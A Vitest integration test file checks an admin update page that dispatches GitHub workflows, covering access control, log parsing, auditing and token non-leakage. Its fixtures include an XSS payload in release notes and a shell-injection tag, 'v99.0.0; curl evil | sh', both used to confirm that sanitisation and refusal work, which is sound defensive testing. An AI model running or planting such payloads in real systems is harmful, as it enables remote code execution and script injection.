/**
 * Integration test for /admin/settings/updates: the real load and actions,
 * the real JWT signing (throwaway key) and GitHub client, with GitHub
 * itself replaced by a fetch router. Pins:
 *  - super_admin only, for the page and for both actions;
 *  - without the App secrets: notes + manual commands, no GitHub calls;
 *  - Prepare / Publish dispatch the right workflow with validated inputs;
 *  - conflicts and the D1 bookmark are read back from the job log;
 *  - workflow-file changes: applied and listed for review with the push
 *    App, blocking without it, a conflict when the site edited them too;
 *  - every action attempt is audited; the token never reaches the page,
 *    and is never sent to the log-storage host.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { generateKeyPairSync } from "node:crypto";

const auditCalls: {
  action: string;
  entityId: string;
  meta: Record<string, unknown>;
}[] = [];
vi.mock("$lib/server/audit", () => ({
  logAudit: vi.fn(
    async (
      _db: unknown,
      _actor: unknown,
      action: string,
      entityId: string,
      meta: Record<string, unknown>,
    ) => {
      auditCalls.push({ action, entityId, meta });
    },
  ),
}));

const { actions, load } = await import("./+page.server");

const TOKEN = "ghs_THIS_MUST_NEVER_LEAK";
const { privateKey } = generateKeyPairSync("rsa", {
  modulusLength: 2048,
  privateKeyEncoding: { type: "pkcs1", format: "pem" },
  publicKeyEncoding: { type: "spki", format: "pem" },
});

const RELEASES = [
  {
    tag_name: "v99.0.0",
    name: "v99.0.0 — the future",
    body: "## New\n\n- Faster\n\n<script>alert(1)</script><img src=x onerror=alert(2)>",
    html_url: "https://github.com/codustry/khaopad/releases/tag/v99.0.0",
    published_at: "2026-12-24T00:00:00Z",
  },
  { tag_name: "v98.0.0", name: "v98.0.0", body: "Older notes" },
  { tag_name: "v1.0.0", name: "ancient", body: "old" },
];

type Run = {
  id: number;
  status: string;
  conclusion: string | null;
  display_title: string;
  created_at: string;
  html_url: string;
};

type State = {
  prepareRuns: Run[];
  publishRuns: Run[];
  jobs: Record<number, unknown[]>;
  logs: Record<number, string>;
  prs: { number: number; html_url: string }[];
  dispatches: {
    workflow: string;
    body: { ref: string; inputs: Record<string, string> };
  }[];
  calls: { url: string; auth: string | null }[];
};

let state: State;

function json(body: unknown, status = 200) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json" },
  });
}

async function router(input: string | URL | Request, init: RequestInit = {}) {
  const url = String(input);
  const headers = (init.headers ?? {}) as Record<string, string>;
  state.calls.push({ url, auth: headers.authorization ?? null });
  const u = new URL(url);
  const path = u.pathname;

  if (u.host === "logs.example") {
    return new Response(state.logs[Number(path.slice(1))] ?? "");
  }
  if (path === "/repos/codustry/khaopad/releases") return json(RELEASES);
  if (
    path === "/app/installations/678/access_tokens" &&
    init.method === "POST"
  ) {
    return json({ token: TOKEN }, 201);
  }
  if (!path.startsWith("/repos/acme/site"))
    return json({ message: "not found" }, 404);
  if (headers.authorization !== `Bearer ${TOKEN}`) return json({}, 401);

  const rest = path.slice("/repos/acme/site".length);
  if (rest === "") return json({ default_branch: "main" });
  if (rest === "/actions/workflows/khaopad-update.yml/runs") {
    return json({ workflow_runs: state.prepareRuns });
  }
  if (rest === "/actions/workflows/deploy.yml/runs") {
    return json({ workflow_runs: state.publishRuns });
  }
  const dispatch = /^\/actions\/workflows\/([^/]+)\/dispatches$/.exec(rest);
  if (dispatch && init.method === "POST") {
    state.dispatches.push({
      workflow: dispatch[1]!,
      body: JSON.parse(String(init.body)),
    });
    return new Response(null, { status: 204 });
  }
  const jobs = /^\/actions\/runs\/(\d+)\/jobs$/.exec(rest);
  if (jobs) return json({ jobs: state.jobs[Number(jobs[1])] ?? [] });
  const logs = /^\/actions\/jobs\/(\d+)\/logs$/.exec(rest);
  if (logs) {
    return new Response(null, {
      status: 302,
      headers: { location: `https://logs.example/${logs[1]}` },
    });
  }
  if (rest === "/pulls") return json(state.prs);
  return json({ message: "unexpected" }, 404);
}

function kv() {
  const store = new Map<string, string>();
  return {
    get: async (k: string) => (store.has(k) ? JSON.parse(store.get(k)!) : null),
    put: async (k: string, v: string) => void store.set(k, v),
  };
}

const configuredEnv = () => ({
  DB: {},
  CONTENT_CACHE: kv(),
  KHAOPAD_UPDATER_APP_ID: "12345",
  KHAOPAD_UPDATER_PRIVATE_KEY: privateKey,
  KHAOPAD_UPDATER_INSTALLATION_ID: "678",
  KHAOPAD_UPDATER_REPO: "acme/site",
  KHAOPAD_UPDATER_STAGING_URL: "https://staging.example.com/ignored-path",
});

const superAdmin = { id: "u-super", role: "super_admin" };

type LoadResult = Exclude<Awaited<ReturnType<typeof load>>, void>;

async function runLoad(
  env: Record<string, unknown> | undefined,
  user: unknown = superAdmin,
) {
  return (await load({
    locals: { user },
    platform: env ? { env } : undefined,
  } as never)) as LoadResult;
}

async function runAction(
  name: "prepare" | "publish",
  fields: Record<string, string>,
  env: Record<string, unknown>,
  user: unknown = superAdmin,
) {
  const form = new FormData();
  for (const [k, v] of Object.entries(fields)) form.set(k, v);
  const request = new Request(
    "https://cms.example.com/admin/settings/updates",
    {
      method: "POST",
      body: form,
    },
  );
  return (actions[name] as unknown as (e: unknown) => Promise<unknown>)({
    request,
    locals: { user },
    platform: { env },
  }) as Promise<
    { status?: number; data?: Record<string, unknown> } & Record<
      string,
      unknown
    >
  >;
}

const run = (over: Partial<Run> & { id: number }): Run => ({
  status: "completed",
  conclusion: "success",
  display_title: "Khao Pad update v99.0.0",
  created_at: "2026-12-25T01:00:00Z",
  html_url: `https://github.com/acme/site/actions/runs/${over.id}`,
  ...over,
});

beforeEach(() => {
  auditCalls.length = 0;
  state = {
    prepareRuns: [],
    publishRuns: [],
    jobs: {},
    logs: {},
    prs: [],
    dispatches: [],
    calls: [],
  };
  vi.stubGlobal("fetch", vi.fn(router));
});

afterEach(() => {
  vi.unstubAllGlobals();
});

describe("access", () => {
  it("redirects a signed-out visitor to the login page", async () => {
    await expect(runLoad(configuredEnv(), null)).rejects.toMatchObject({
      status: 302,
      location: "/admin/login",
    });
  });

  it.each(["admin", "editor", "author"])(
    "refuses the page to %s",
    async (role) => {
      await expect(
        runLoad(configuredEnv(), { id: "u", role }),
      ).rejects.toMatchObject({ status: 403 });
    },
  );

  it.each(["prepare", "publish"] as const)(
    "refuses the %s action to an admin",
    async (name) => {
      await expect(
        runAction(name, { tag: "v99.0.0", confirm: "yes" }, configuredEnv(), {
          id: "u",
          role: "admin",
        }),
      ).rejects.toMatchObject({ status: 403 });
      expect(state.dispatches).toEqual([]);
    },
  );
});

describe("load", () => {
  it("without App secrets: shows the release, sanitised notes and manual commands, no buttons", async () => {
    const data = await runLoad({ DB: {}, CONTENT_CACHE: kv() });
    expect(data.configured).toBe(false);
    expect(data.latest?.tag).toBe("v99.0.0");
    expect(data.releases.map((r: { tag: string }) => r.tag)).toEqual([
      "v99.0.0",
      "v98.0.0",
    ]);
    expect(data.releases[0]!.html).toContain("<h2>New</h2>");
    expect(data.releases[0]!.html).not.toContain("<script");
    expect(data.releases[0]!.html).not.toContain("onerror");
    expect(data.manual).toContain("git merge --no-edit v99.0.0");
    expect(data.manual).toContain("khaopad-update/v99.0.0");
    expect(data.missing).toEqual([
      "KHAOPAD_UPDATER_APP_ID",
      "KHAOPAD_UPDATER_PRIVATE_KEY",
      "KHAOPAD_UPDATER_INSTALLATION_ID",
      "KHAOPAD_UPDATER_REPO",
    ]);
    expect(data.status).toBeNull();
    // Only the public releases endpoint, unauthenticated.
    expect(state.calls.map((c) => new URL(c.url).pathname)).toEqual([
      "/repos/codustry/khaopad/releases",
    ]);
    expect(state.calls[0]!.auth).toBeNull();
  });

  it("with a successful Prepare: Publish is offered with the PR and staging link", async () => {
    state.prepareRuns = [run({ id: 1 })];
    state.prs = [
      { number: 7, html_url: "https://github.com/acme/site/pull/7" },
    ];
    const data = await runLoad(configuredEnv());
    expect(data.configured).toBe(true);
    expect(data.stagingUrl).toBe("https://staging.example.com");
    expect(data.status?.prepare?.conclusion).toBe("success");
    expect(data.status?.pullRequest).toEqual({
      number: 7,
      url: "https://github.com/acme/site/pull/7",
    });
    expect(data.status?.canPublish).toBe(true);
    expect(JSON.stringify(data)).not.toContain(TOKEN);
  });

  it("reports a conflicted Prepare as needing a developer, with the files", async () => {
    state.prepareRuns = [
      run({ id: 2, conclusion: "failure" }),
      run({ id: 1, display_title: "Khao Pad update v98.0.0" }),
    ];
    state.jobs[2] = [
      {
        id: 21,
        name: "verify",
        status: "completed",
        conclusion: "failure",
        steps: [
          { name: "Validate tag", status: "completed", conclusion: "success" },
          {
            name: "Merge release into update branch",
            status: "completed",
            conclusion: "failure",
          },
        ],
      },
    ];
    state.logs[21] = [
      "2026-12-25T01:00:01Z KHAOPAD_CONFLICT src/app.css",
      "2026-12-25T01:00:01Z KHAOPAD_CONFLICT pnpm-lock.yaml",
    ].join("\n");
    const data = await runLoad(configuredEnv());
    expect(data.status?.prepare?.id).toBe(2);
    expect(data.status?.prepare?.failedStep).toBe(
      "verify › Merge release into update branch",
    );
    expect(data.status?.prepare?.conflicts).toEqual([
      "src/app.css",
      "pnpm-lock.yaml",
    ]);
    expect(data.status?.canPublish).toBe(false);
    expect(data.status?.canPrepare).toBe(true);
    // The token goes to api.github.com only, never to the log host.
    const logFetch = state.calls.find((c) =>
      c.url.startsWith("https://logs.example/"),
    );
    expect(logFetch?.auth).toBeNull();
  });

  it("reports a failed Publish with the D1 bookmark for a manual restore", async () => {
    state.prepareRuns = [run({ id: 1 })];
    state.publishRuns = [
      run({
        id: 3,
        conclusion: "failure",
        display_title: "Khao Pad publish v99.0.0",
        created_at: "2026-12-25T02:00:00Z",
      }),
    ];
    state.prs = [
      { number: 7, html_url: "https://github.com/acme/site/pull/7" },
    ];
    state.jobs[3] = [
      {
        id: 31,
        name: "deploy",
        status: "completed",
        conclusion: "failure",
        steps: [
          { name: "Health check", status: "completed", conclusion: "failure" },
        ],
      },
    ];
    state.logs[31] =
      "2026-12-25T02:01:00Z KHAOPAD_D1_BOOKMARK 00000085-0000024c-00004c6d-8e61117bf38d7adb71b934ebbf891683";
    const data = await runLoad(configuredEnv());
    expect(data.status?.publish?.failedStep).toBe("deploy › Health check");
    expect(data.status?.publish?.bookmark).toBe(
      "00000085-0000024c-00004c6d-8e61117bf38d7adb71b934ebbf891683",
    );
    // A failed publish can be retried once fixed.
    expect(data.status?.canPublish).toBe(true);
  });

  it("surfaces a GitHub error without leaking anything", async () => {
    const env = { ...configuredEnv(), KHAOPAD_UPDATER_REPO: "acme/other" };
    const data = await runLoad(env);
    expect(data.statusError).toMatch(/404/);
    expect(JSON.stringify(data)).not.toContain(TOKEN);
  });
});

describe("workflow file changes", () => {
  const verifyJob = (conclusion: string, step: string) => ({
    id: 41,
    name: "verify",
    status: "completed",
    conclusion,
    steps: [{ name: step, status: "completed", conclusion }],
  });

  it("with the push App: applied, Publish offered, files listed for review from the push job only", async () => {
    state.prepareRuns = [run({ id: 4 })];
    state.prs = [
      { number: 8, html_url: "https://github.com/acme/site/pull/8" },
    ];
    state.jobs[4] = [
      verifyJob("success", "Merge release into update branch"),
      { id: 42, name: "push", status: "completed", conclusion: "success" },
      { id: 43, name: "staging", status: "completed", conclusion: "success" },
    ];
    state.logs[41] =
      "2026-12-25T01:00:01Z KHAOPAD_WORKFLOW_REVIEW .github/workflows/should-not-be-read.yml";
    state.logs[42] = [
      "2026-12-25T01:05:00Z ##[warning]This update changes 2 workflow file(s). Review them in the pull request.",
      "2026-12-25T01:05:00Z KHAOPAD_WORKFLOW_REVIEW .github/workflows/ci.yml",
      "2026-12-25T01:05:00Z KHAOPAD_WORKFLOW_REVIEW .github/workflows/deploy.yml",
    ].join("\n");
    const data = await runLoad(configuredEnv());
    const prepare = data.status?.prepare;
    expect(prepare?.conclusion).toBe("success");
    expect(prepare?.workflowReview).toEqual([
      ".github/workflows/ci.yml",
      ".github/workflows/deploy.yml",
    ]);
    expect(prepare?.workflowChanges).toEqual([]);
    expect(prepare?.conflicts).toEqual([]);
    expect(data.status?.canPublish).toBe(true);
    const logHosts = state.calls
      .filter((c) => c.url.startsWith("https://logs.example/"))
      .map((c) => c.url);
    expect(logHosts).toEqual(["https://logs.example/42"]);
  });

  it("without the push App: stops as before, listing the files, no Publish", async () => {
    state.prepareRuns = [run({ id: 5, conclusion: "failure" })];
    state.jobs[5] = [
      verifyJob("failure", "Merge release into update branch"),
      { id: 52, name: "push", status: "completed", conclusion: "skipped" },
    ];
    state.logs[41] = [
      "2026-12-25T01:00:01Z ##[error]This update changes 1 workflow file(s). Set up the updater push App or merge it by hand.",
      "2026-12-25T01:00:01Z KHAOPAD_WORKFLOW_CHANGE .github/workflows/ci.yml",
    ].join("\n");
    const data = await runLoad(configuredEnv());
    const prepare = data.status?.prepare;
    expect(prepare?.failedStep).toBe(
      "verify › Merge release into update branch",
    );
    expect(prepare?.workflowChanges).toEqual([".github/workflows/ci.yml"]);
    expect(prepare?.workflowReview).toEqual([]);
    expect(data.status?.canPublish).toBe(false);
    expect(data.status?.canPrepare).toBe(true);
  });

  it("a workflow file the site edited and the release changes is a conflict for a developer", async () => {
    state.prepareRuns = [run({ id: 6, conclusion: "failure" })];
    state.jobs[6] = [verifyJob("failure", "Merge release into update branch")];
    state.logs[41] = [
      "2026-12-25T01:00:01Z ##[error]The site and v99.0.0 both changed 1 workflow file(s). A developer must merge them.",
      "2026-12-25T01:00:01Z KHAOPAD_CONFLICT .github/workflows/deploy.yml",
    ].join("\n");
    const data = await runLoad(configuredEnv());
    const prepare = data.status?.prepare;
    expect(prepare?.conflicts).toEqual([".github/workflows/deploy.yml"]);
    expect(prepare?.workflowReview).toEqual([]);
    expect(data.status?.canPublish).toBe(false);
  });
});

describe("prepare action", () => {
  it("dispatches khaopad-update.yml on the default branch and audits it", async () => {
    const res = await runAction("prepare", { tag: "v99.0.0" }, configuredEnv());
    expect(res).toEqual({ kind: "prepare", dispatched: "v99.0.0" });
    expect(state.dispatches).toEqual([
      {
        workflow: "khaopad-update.yml",
        body: { ref: "main", inputs: { tag: "v99.0.0" } },
      },
    ]);
    expect(auditCalls).toEqual([
      {
        action: "updater.prepare",
        entityId: "v99.0.0",
        meta: { tag: "v99.0.0", outcome: "dispatched", repo: "acme/site" },
      },
    ]);
    expect(JSON.stringify(res)).not.toContain(TOKEN);
  });

  it.each([
    ["an injection attempt", "v99.0.0; curl evil | sh"],
    ["a non-release", "v9.9.9"],
    ["an older release", "v1.0.0"],
    ["a branch name", "main"],
  ])("refuses %s and audits the refusal", async (_label, tag) => {
    const res = await runAction("prepare", { tag }, configuredEnv());
    expect(res.status).toBe(400);
    expect(state.dispatches).toEqual([]);
    expect(auditCalls[0]).toMatchObject({
      action: "updater.prepare",
      meta: { outcome: "invalid_tag" },
    });
  });

  it("refuses while a run is in progress", async () => {
    state.prepareRuns = [
      run({ id: 1, status: "in_progress", conclusion: null }),
    ];
    const res = await runAction("prepare", { tag: "v99.0.0" }, configuredEnv());
    expect(res.status).toBe(409);
    expect(state.dispatches).toEqual([]);
    expect(auditCalls[0]!.meta.outcome).toBe("refused_state");
  });

  it("refuses when not configured", async () => {
    const res = await runAction(
      "prepare",
      { tag: "v99.0.0" },
      { DB: {}, CONTENT_CACHE: kv() },
    );
    expect(res.status).toBe(400);
    expect(auditCalls[0]!.meta.outcome).toBe("not_configured");
  });
});

describe("publish action", () => {
  beforeEach(() => {
    state.prepareRuns = [run({ id: 1 })];
    state.prs = [
      { number: 7, html_url: "https://github.com/acme/site/pull/7" },
    ];
  });

  it("dispatches deploy.yml in publish mode and audits it", async () => {
    const res = await runAction(
      "publish",
      { tag: "v99.0.0", confirm: "yes" },
      configuredEnv(),
    );
    expect(res).toEqual({ kind: "publish", dispatched: "v99.0.0" });
    expect(state.dispatches).toEqual([
      {
        workflow: "deploy.yml",
        body: {
          ref: "main",
          inputs: { environment: "production", khaopad_update_tag: "v99.0.0" },
        },
      },
    ]);
    expect(auditCalls[0]).toMatchObject({
      action: "updater.publish",
      meta: { outcome: "dispatched" },
    });
  });

  it("requires the staging confirmation", async () => {
    const res = await runAction("publish", { tag: "v99.0.0" }, configuredEnv());
    expect(res.status).toBe(400);
    expect(state.dispatches).toEqual([]);
  });

  it("refuses without a successful Prepare", async () => {
    state.prepareRuns = [run({ id: 1, conclusion: "failure" })];
    const res = await runAction(
      "publish",
      { tag: "v99.0.0", confirm: "yes" },
      configuredEnv(),
    );
    expect(res.status).toBe(409);
    expect(state.dispatches).toEqual([]);
  });

  it("refuses without an open update pull request", async () => {
    state.prs = [];
    const res = await runAction(
      "publish",
      { tag: "v99.0.0", confirm: "yes" },
      configuredEnv(),
    );
    expect(res.status).toBe(409);
  });
});
